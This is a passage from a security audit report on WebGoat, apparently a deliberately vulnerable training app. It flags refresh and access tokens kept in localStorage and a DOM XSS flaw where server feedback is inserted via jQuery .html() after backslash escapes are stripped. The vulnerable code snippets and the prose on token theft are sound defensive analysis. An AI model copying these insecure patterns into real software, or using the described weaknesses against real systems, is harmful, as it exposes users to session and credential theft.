- **CWE**: CWE-522 (insecure credential storage) / CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are stored in `localStorage`, which is accessible to any JavaScript running on the page. Any XSS vulnerability allows an attacker to exfiltrate the refresh token and maintain access even after password changes. Tokens should be kept in memory or HttpOnly, Secure cookies.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM XSS via injection of server-controlled feedback/output into HTML
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    ...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: The `feedback` and `output` values come from the AJAX response of lesson assignment endpoints (line 113-121), which in many lessons echo back user-supplied input (e.g., reflected output of submitted form fields). These values are inserted with jQuery `.html()`, so any HTML/script content is executed in the user's browser. Additionally, `removeSlashesFromJSON` (line 164-169) strips backslash escapes (`\\x` → `x`), which can undo server-side escaping/encoding of quotes and tags, allowing an attacker to smuggle payloads past server-side sanitization. Impact: arbitrary JavaScript execution in the session of the logged-in WebGoat user (session cookie theft, actions on behalf of the user).
